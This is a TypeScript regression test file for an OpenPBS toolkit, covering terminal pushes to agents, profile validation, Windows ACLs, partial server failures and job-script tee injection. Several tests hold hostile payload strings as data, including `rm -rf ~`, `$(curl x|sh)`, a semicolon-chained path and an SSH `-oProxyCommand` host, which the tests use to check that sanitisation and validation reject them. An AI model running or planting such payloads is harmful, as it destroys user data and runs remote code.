// Regression tests for the audit of 1eb8a60: terminal pushes, profile edits and validation,
// Windows ACLs, partial PBS failures, the tee preamble under errexit, subjobs and arrays.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtempSync, writeFileSync, readFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { spawnSync } from 'node:child_process'

process.env.OPENPBS_TOOLKIT_HOME = mkdtempSync(join(tmpdir(), 'opbs-fixes-'))
const { Toolkit, typedLine } = await import('../src/worker/service.ts')
const { buildProfile, effectiveProfile } = await import('../src/core/profiles.ts')
const { windowsPrivateAclArgs } = await import('../src/core/paths.ts')
const { collect, batchScript } = await import('../src/core/collect.ts')
const { detectEvents, findJob } = await import('../src/core/events.ts')
const { injectTee } = await import('../src/core/livelog.ts')
import type { Job, Snapshot } from '../src/core/types.ts'
import type { WatchesFile } from '../src/core/events.ts'

test('H4: typed text cannot expand, chain, redirect or quote in a shell', () => {
  const evil = '[opbs] 1.pbs101 (`rm -rf ~`) on p finished: exit 0. PBS comment: "$(curl x|sh); echo pwned > /tmp/x && true\nnext line" \'q\' {a} *?!'
  const line = typedLine(evil)
  assert.ok(line.startsWith('PBS job event: '), line)
  for (const ch of ['`', '$', '|', ';', '&', '>', '<', '"', "'", '\n', '{', '}', '*', '?', '!', '~', '\\']) assert.ok(!line.includes(ch), `no ${JSON.stringify(ch)} in ${line}`)
  assert.match(line, /1\.pbs101 .*finished: exit 0/)
  // And in a real shell it executes nothing: bash parses it as one unknown command.
  const sh = spawnSync('bash', ['-c', line], { encoding: 'utf8' })
  assert.notEqual(sh.status, 0)
  assert.match(sh.stderr, /command not found|syntax error/)
})

test('H4: events are typed only into a finished turn of the same agent session', async () => {
  const typed: string[] = []
  let agent: { state: 'working' | 'blocked' | 'waiting' | 'done'; sessionId?: string } | null = { state: 'blocked', sessionId: 's1' }
  const tk = new Toolkit({
    getPassword: async () => null,
    setPassword: async () => {},
    deletePassword: async () => {},
    getLocks: async () => [],
    setLocks: async () => {},
    settings: async () => ({}),
    notify: () => {},
    statusBar: () => {},
    changed: () => {},
    sendToTerminal: async (_t, text) => (typed.push(text), true),
    agentInfo: async () => agent,
    log: () => {}
  })
  const queue = (sessionId?: string) => ((tk as unknown as { pending: unknown[] }).pending.push({ terminalId: 't1', sessionId, text: '[opbs] job done', queuedAt: Date.now() }))
  queue('s1')
  await tk.flushPushes()
  assert.deepEqual(typed, [], 'blocked = waiting for a person (maybe a permission prompt): never typed')
  agent = { state: 'waiting', sessionId: 's1' }
  await tk.flushPushes()
  assert.deepEqual(typed, [], 'waiting: never typed')
  agent = { state: 'done', sessionId: 's2' }
  await tk.flushPushes()
  assert.deepEqual(typed, [], 'another session now runs in that terminal: dropped')
  queue('s2')
  await tk.flushPushes()
  assert.deepEqual(typed, ['PBS job event: job done'])
  queue('s2')
  await tk.flushPushes()
  assert.equal(typed.length, 1, 'not typed again right after a delivery')
  tk.onAgentStatus({ terminalId: 't1', sessionId: 's2', state: 'done' })
  await tk.flushPushes()
  assert.equal(typed.length, 2, 'after Orca reports the next turn end, it goes')
  agent = null
  queue('s2')
  tk.onAgentStatus({ terminalId: 't1', state: 'done' })
  await tk.flushPushes()
  assert.equal(typed.length, 2, 'no agent in the terminal: dropped, never typed into a shell')
})

const H = 'login.hpc.example.org'

test('H5: values that reach a remote shell are validated', () => {
  assert.throws(() => buildProfile({ name: 'p', host: 'h', user: 'a', pbsBin: '/opt/my pbs/bin' }), /PBS bin/)
  assert.throws(() => buildProfile({ name: 'p', host: 'h', user: 'a', pbsBin: '/opt/pbs;rm -rf ~' }), /PBS bin/)
  assert.throws(() => buildProfile({ name: 'p', host: '-oProxyCommand=x', user: 'a' }), /host/)
  assert.throws(() => buildProfile({ name: 'p', user: 'a' }), /host is required/)
  assert.throws(() => buildProfile({ name: 'p', host: H, user: 'a$(x)' }), /user/)
  assert.throws(() => buildProfile({ name: 'p', host: H, user: 'a', scratch: 'relative/dir' }), /scratch/)
  assert.throws(() => buildProfile({ name: 'p', host: H, user: 'a', projects: [{ code: '1;2' }] }), /project/)
  assert.throws(() => buildProfile({ name: 'p', host: H, user: 'a', timezone: 'Mars/Olympus' }), /time zone/)
  assert.throws(() => buildProfile({ name: 'p', host: H, user: 'a', auth: 'kerberos' as never }), /auth/)
  assert.equal(buildProfile({ name: 'p', host: H, user: 'a', scratch: '$HOME/scratch' }).scratch, '$HOME/scratch')
})

test('profile edits change only what they name', () => {
  const custom = buildProfile({ name: 'p', user: 'alice', host: 'login2.example.org', auth: 'key', keyPath: '/keys/id_hpc', pbsServers: ['pbs101'], scratch: '/data/alice', projects: [{ code: 'A1' }, { code: 'B2' }], defaultProject: 'B2', jumps: [{ host: 'vega', keyPath: '/k1' }, { host: 'inner', keyPath: '/k2' }], enabled: false })
  const edited = buildProfile({ name: 'p', projects: [{ code: 'A1' }, { code: 'B2' }, { code: 'C3' }] }, custom)
  assert.equal(edited.host, 'login2.example.org')
  assert.deepEqual(edited.pbsServers, ['pbs101'])
  assert.equal(edited.scratch, '/data/alice')
  assert.equal(edited.defaultProject, 'B2')
  assert.deepEqual(edited.jumps, custom.jumps, 'per-hop keys kept')
  assert.equal(edited.enabled, false, 'still disabled')
  assert.equal(edited.auth, 'key')
  assert.equal(edited.keyPath, '/keys/id_hpc')
  assert.equal(buildProfile({ name: 'p', keyPath: '' }, custom).keyPath, undefined, "'' clears the key file")
  assert.equal(buildProfile({ name: 'p', auth: 'password' }, custom).keyPath, undefined, 'password login keeps no key file')
  assert.equal(buildProfile({ name: 'p', scratch: '' }, custom).scratch, undefined, "'' clears the work directory")
  const cleared = buildProfile({ name: 'p', projects: [] }, custom)
  assert.equal(cleared.defaultProject, undefined, 'no stale default charge code')
  assert.equal(buildProfile({ name: 'n', host: H, user: 'a' }).auth, 'password', 'profiles without auth (older ones) use a password')
})

test('discovered facts fill in what the user left unset, and a host change drops them', () => {
  const discovered = { at: 1, pbsServers: ['pbs1', 'pbs2'], defaultPbsServer: 'pbs1', pbsBin: '/opt/openpbs/bin', timezone: 'Europe/Berlin', loginShell: '/bin/bash' }
  const p = { ...buildProfile({ name: 'p', host: H, user: 'alice' }), discovered }
  const e = effectiveProfile(p)
  assert.deepEqual(e.pbsServers, ['pbs1', 'pbs2'])
  assert.equal(e.defaultPbsServer, 'pbs1')
  assert.equal(e.pbsBin, '/opt/openpbs/bin')
  assert.equal(e.timezone, 'Europe/Berlin')
  const own = effectiveProfile({ ...p, pbsServers: ['main'], timezone: 'UTC', pbsBin: '/usr/pbs/bin' })
  assert.deepEqual([own.pbsServers, own.defaultPbsServer, own.timezone, own.pbsBin], [['main'], 'main', 'UTC', '/usr/pbs/bin'], "the user's settings win")
  const bare = effectiveProfile(buildProfile({ name: 'p', host: H, user: 'alice' }))
  assert.deepEqual([bare.pbsServers, bare.pbsBin, bare.timezone], [[], '/opt/pbs/bin', 'UTC'])
  assert.deepEqual(buildProfile({ name: 'p', projects: [] }, p).discovered, discovered, 'kept while the host stays')
  assert.equal(buildProfile({ name: 'p', host: 'other.example.org' }, p).discovered, undefined, 'another host: discover again')
})

test('H6: Windows ACL arguments grant only the current user and SYSTEM, without inheritance', () => {
  const args = windowsPrivateAclArgs('C:\\Users\\alice\\.openpbs-toolkit', { USERDOMAIN: 'LAB', USERNAME: 'alice' })
  assert.deepEqual(args.slice(0, 2), ['C:\\Users\\alice\\.openpbs-toolkit', '/inheritance:r'])
  assert.ok(args.includes('LAB\\alice:(OI)(CI)F'))
  assert.ok(args.includes('*S-1-5-18:(OI)(CI)F'))
  assert.equal(args.filter((a) => a === '/grant:r').length, 2)
})

const job = (id: string, server: string, state = 'R', extra: Partial<Job> = {}): Job => ({ id, name: 'x', owner: 'alice', state, queue: 'aiq1', pbsServer: server, requested: {}, used: {}, nodes: [], isArray: false, subjobs: [], gpuUsage: [], fromHistory: true, ...extra })

test('one PBS server down: its jobs are kept and a watch does not vanish', async () => {
  const p = buildProfile({ name: 'p', host: H, user: 'alice', pbsServers: ['pbs101', 'pbs102'] })
  const prev: Snapshot = { profile: 'p', host: H, collectedAt: 0, durationMs: 0, ok: true, errors: [], jobs: [job('500.pbs101', 'pbs102')], info: { servers: [], pools: [], queues: [], reservations: [] } }
  // pbs101 answers with no jobs; pbs102 is unreachable.
  const runner = async (script: string) => {
    const fake = script
      .replace(/run 'qstat_x\.pbs101' .*/, `run 'qstat_x.pbs101' printf '%s' '{"Jobs":{}}'`)
      .replace(/run 'qstat_x\.pbs102' .*/, `run 'qstat_x.pbs102' sh -c 'echo "Connection refused" >&2; exit 255'`)
    const r = spawnSync('bash', ['-s'], { input: fake, encoding: 'utf8' })
    return { code: r.status, stdout: r.stdout, stderr: r.stderr }
  }
  const snap = await collect(p, runner, { jobs: true, cluster: false, account: false }, prev)
  assert.equal(snap.jobsComplete, false)
  assert.deepEqual(snap.jobs.map((j) => j.id), ['500.pbs101'], 'kept from the last snapshot')
  // Even if it were gone, an incomplete poll does not count towards "vanished".
  const watches: WatchesFile = { version: 1, watches: [{ jobId: '777.pbs101', profile: 'p', createdAt: Date.now() - 3600_000 }] }
  for (let i = 0; i < 5; i++) assert.deepEqual(detectEvents(watches, 'p', [], Date.now(), { complete: false }), [])
  assert.equal(watches.watches[0]!.done, undefined)
  assert.ok(batchScript([]).length > 0)
})

test('tee preamble: set -e and an unwritable log dir do not kill the job; own EXIT trap is reported', () => {
  const dir = mkdtempSync(join(tmpdir(), 'opbs-tee-'))
  const blocker = join(dir, 'file')
  writeFileSync(blocker, 'x')
  // The log directory sits under a regular file, so it cannot be created.
  const r = injectTee('#!/bin/bash -e\n#PBS -N t\nset -u\necho body ran\nexit 5\n', `${blocker}/live`)
  assert.ok(r.injected)
  const script = join(dir, 'job.sh')
  writeFileSync(script, r.script)
  const out = spawnSync('bash', ['-e', script], { encoding: 'utf8', env: { ...process.env, PBS_JOBID: '9.pbs101' } })
  assert.match(out.stdout, /body ran/)
  assert.equal(out.status, 5, 'exit status unchanged')
  // errexit is restored for the user's code.
  const r2 = injectTee('#!/bin/bash\nset -e\nfalse\necho should-not-print\n', join(dir, 'live'))
  writeFileSync(script, r2.script)
  const out2 = spawnSync('bash', ['-e', script], { encoding: 'utf8', env: { ...process.env, PBS_JOBID: '10.pbs101' } })
  assert.ok(!out2.stdout.includes('should-not-print'))
  assert.match(readFileSync(join(dir, 'live', '10.pbs101.log'), 'utf8'), /\[opbs\] job 10\.pbs101 started on .*\n[\s\S]*exited with status 1/)
  const trapped = injectTee('#!/bin/bash\ntrap cleanup EXIT\necho hi\n', '/x')
  assert.ok(trapped.injected && trapped.warning && /EXIT trap/.test(trapped.warning))
  assert.equal(injectTee('echo hi\n', '/x', { loginShellIsBash: false }).injected, false, 'unknown login shell: left alone')
  assert.equal(injectTee('#!/bin/bash\necho hi\n', '/x', { shell: '/bin/tcsh' }).injected, false, 'qsub -S wins')
})

test('subjobs can be watched; arrays report progress by quarter', () => {
  const sub = (i: number, state: string, exitStatus?: number) => ({ id: `42[${i}].pbs101`, index: i, state, nodes: [], exitStatus })
  const arr = job('42[].pbs101', 'pbs102', 'B', { isArray: true, name: 'sweep', subjobs: [sub(0, 'F', 0), sub(1, 'R'), sub(2, 'Q'), sub(3, 'Q')] })
  const one = findJob([arr], '42[0].pbs101')
  assert.equal(one?.state, 'F')
  assert.equal(one?.exitStatus, 0)
  assert.equal(findJob([arr], '42[1]')?.state, 'R')
  assert.equal(findJob([arr], '42[9].pbs101'), undefined)
  const w = { version: 1 as const, watches: [{ jobId: '42[].pbs101', profile: 'p', createdAt: Date.now() }, { jobId: '42[0].pbs101', profile: 'p', createdAt: Date.now() }] }
  const ev = detectEvents(w, 'p', [arr])
  assert.deepEqual(ev.map((e) => `${e.jobId}:${e.kind}`).sort(), ['42[0].pbs101:finished', '42[].pbs101:array-progress'])
  arr.subjobs = [sub(0, 'F', 0), sub(1, 'F', 1), sub(2, 'R'), sub(3, 'Q')]
  assert.deepEqual(detectEvents(w, 'p', [arr]).map((e) => e.kind), ['array-progress'], '50 %')
  assert.deepEqual(detectEvents(w, 'p', [arr]), [], 'once per quarter')
})
